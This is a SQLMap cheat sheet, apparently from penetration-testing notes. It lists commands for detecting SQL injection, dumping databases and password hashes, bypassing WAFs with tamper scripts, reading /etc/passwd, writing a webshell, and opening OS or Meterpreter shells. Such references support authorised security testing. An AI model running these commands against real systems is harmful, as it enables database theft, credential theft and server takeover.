---
title: SQLMap
description: >-
  SQL injection workflows for captured requests, targeted detection, schema inspection, and reproducible SQLMap sessions.
icon: wand-magic-sparkles
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SQLMap

## SQLMap — Cheat Sheet

{% hint style="info" %}
**What is SQLMap?**

SQLMap automates SQL injection detection and database interaction. Its results depend on the exact request, injectable parameter, database engine, and response comparison; preserve these inputs when reproducing a finding.
{% endhint %}

<details open>

<summary>Basic Enumeration</summary>

{% code title="List all databases" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --dbs
```
{% endcode %}

{% code title="List tables in a specific database" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" -D dbname --tables
```
{% endcode %}

{% code title="List columns in a table" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" -D dbname -T tablename --columns
```
{% endcode %}

{% code title="Dump entire table" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" -D dbname -T tablename --dump
```
{% endcode %}

{% code title="Dump specific columns" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" -D dbname -T users -C username,password --dump
```
{% endcode %}

{% code title="Get current database and user" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --current-db --current-user
```
{% endcode %}

{% code title="Extract database user hashes" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --passwords
```
{% endcode %}

</details>

<details open>

<summary>Request Options</summary>

{% code title="POST request with specific parameter" overflow="wrap" %}
```text
sqlmap -u "http://target.com/login" --data="user=admin&pass=test" -p user
```
{% endcode %}

{% code title="Use saved Burp Suite request file" overflow="wrap" %}
```text
sqlmap -r request.txt
```
{% endcode %}

{% code title="Include authentication cookie" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --cookie="PHPSESSID=abc123"
```
{% endcode %}

{% code title="Add custom header" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" -H "Authorization: Bearer eyJ..."
```
{% endcode %}

{% code title="Specify injection point with * marker" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1*"
```
{% endcode %}

{% code title="Route through Burp Suite proxy" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --proxy="http://127.0.0.1:8080"
```
{% endcode %}

</details>

<details open>

<summary>Technique &amp; Detection</summary>

{% code title="Maximum detection (level 1-5, risk 1-3) — more payloads, more aggressive" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --level=5 --risk=3
```
{% endcode %}

{% code title="Only UNION-based injection" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --technique=UNION
```
{% endcode %}

{% code title="Only Boolean-based blind injection" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --technique=B
```
{% endcode %}

{% code title="Only Time-based blind injection" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --technique=T
```
{% endcode %}

{% code title="Specify target DBMS (mysql/mssql/oracle/postgresql/sqlite)" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --dbms=mysql
```
{% endcode %}

{% code title="String to identify true condition in blind injection" overflow="wrap" %}
```text
sqlmap -u "http://target.com/page?id=1" --string="Welcome"
```
{% endcode %}

</details>

<details open>

<summary>WAF Bypass (Tamper Scripts)</summary>

{% code title="Replace spaces with /**/ comments" overflow="wrap" %}
```text
sqlmap -u "URL" --tamper=space2comment
```
{% endcode %}

{% code title="Randomize keyword casing (SeLeCt, uNiOn)" overflow="wrap" %}
```text
sqlmap -u "URL" --tamper=randomcase
```
{% endcode %}

{% code title="Replace &gt; with NOT BETWEEN 0 AND — WAF bypass" overflow="wrap" %}
```text
sqlmap -u "URL" --tamper=between
```
{% endcode %}

{% code title="URL encode all characters" overflow="wrap" %}
```text
sqlmap -u "URL" --tamper=charencode
```
{% endcode %}

{% code title="Replace spaces with dash comment (-- )" overflow="wrap" %}
```text
sqlmap -u "URL" --tamper=space2dash
```
{% endcode %}

{% code title="Chain multiple tamper scripts" overflow="wrap" %}
```text
sqlmap -u "URL" --tamper=space2comment,randomcase,between
```
{% endcode %}

</details>

<details open>

<summary>File &amp; OS Access</summary>

{% code title="Read file from server (requires FILE privilege)" overflow="wrap" %}
```text
sqlmap -u "URL" --file-read="/etc/passwd"
```
{% endcode %}

{% code title="Write webshell to server" overflow="wrap" %}
```text
sqlmap -u "URL" --file-write=shell.php --file-dest=/var/www/html/shell.php
```
{% endcode %}

{% code title="Interactive OS shell via SQL injection" overflow="wrap" %}
```text
sqlmap -u "URL" --os-shell
```
{% endcode %}

{% code title="Execute single OS command" overflow="wrap" %}
```text
sqlmap -u "URL" --os-cmd="id"
```
{% endcode %}

{% code title="Meterpreter/VNC shell via SQL injection" overflow="wrap" %}
```text
sqlmap -u "URL" --os-pwn
```
{% endcode %}

</details>

<details open>

<summary>Automation &amp; Output</summary>

{% code title="Non-interactive mode — use defaults for all prompts" overflow="wrap" %}
```text
sqlmap -u "URL" --batch
```
{% endcode %}

{% code title="Dump all non-system databases" overflow="wrap" %}
```text
sqlmap -u "URL" --dump-all --exclude-sysdbs
```
{% endcode %}

{% code title="Use 10 threads for faster enumeration" overflow="wrap" %}
```text
sqlmap -u "URL" --threads=10
```
{% endcode %}

{% code title="Automatically detect and test HTML forms" overflow="wrap" %}
```text
sqlmap -u "URL" --forms
```
{% endcode %}

{% code title="Crawl 3 levels deep and test all found parameters" overflow="wrap" %}
```text
sqlmap -u "URL" --crawl=3
```
{% endcode %}

{% code title="Save results to specific directory" overflow="wrap" %}
```text
sqlmap -u "URL" --output-dir=/tmp/sqlmap_results
```
{% endcode %}

</details>
